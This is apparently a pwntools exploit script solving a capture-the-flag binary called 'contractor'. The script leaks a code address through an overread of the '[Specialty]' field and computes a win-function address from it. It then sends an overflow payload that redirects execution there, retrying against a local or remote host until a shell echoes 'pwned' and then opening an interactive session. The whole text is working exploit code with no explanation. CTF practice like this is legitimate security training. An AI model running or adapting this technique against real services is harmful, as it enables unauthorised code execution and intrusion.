from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./contractor"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./glibc/libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    global chall
    while(True):
        _send(b'> ', b'a' * 0x10)
        _send(b'> ', b'b' * 0x100)
        _sendline(b'> ', str(0xdeadbeefdeadbeef).encode())
        _send(b'> ', b'a' * 0x10)
        chall.recvuntil(b'[Specialty]: ')
        chall.recvuntil(b'aaaaaaaaaaaaaaaa')
        _win = int.from_bytes(chall.recv(6), 'little') - 0x80d
        log.info(f'Win: {hex(_win)}')
        _sendline(b'> ', b'4')
        _send(b': ', b'x' * 0x20 + b'\x78' + p(0)[:-1] + p(_win) + b'\n')
        try:
            chall.recvline()
            chall.sendline(b'echo pwned')
            if chall.recvuntil(b'pwned', timeout=2):    # only a shell answers
                break
        except EOFError:
            pass
        chall.close()
        chall = conn()
    check()

if __name__ == "__main__":
    main()
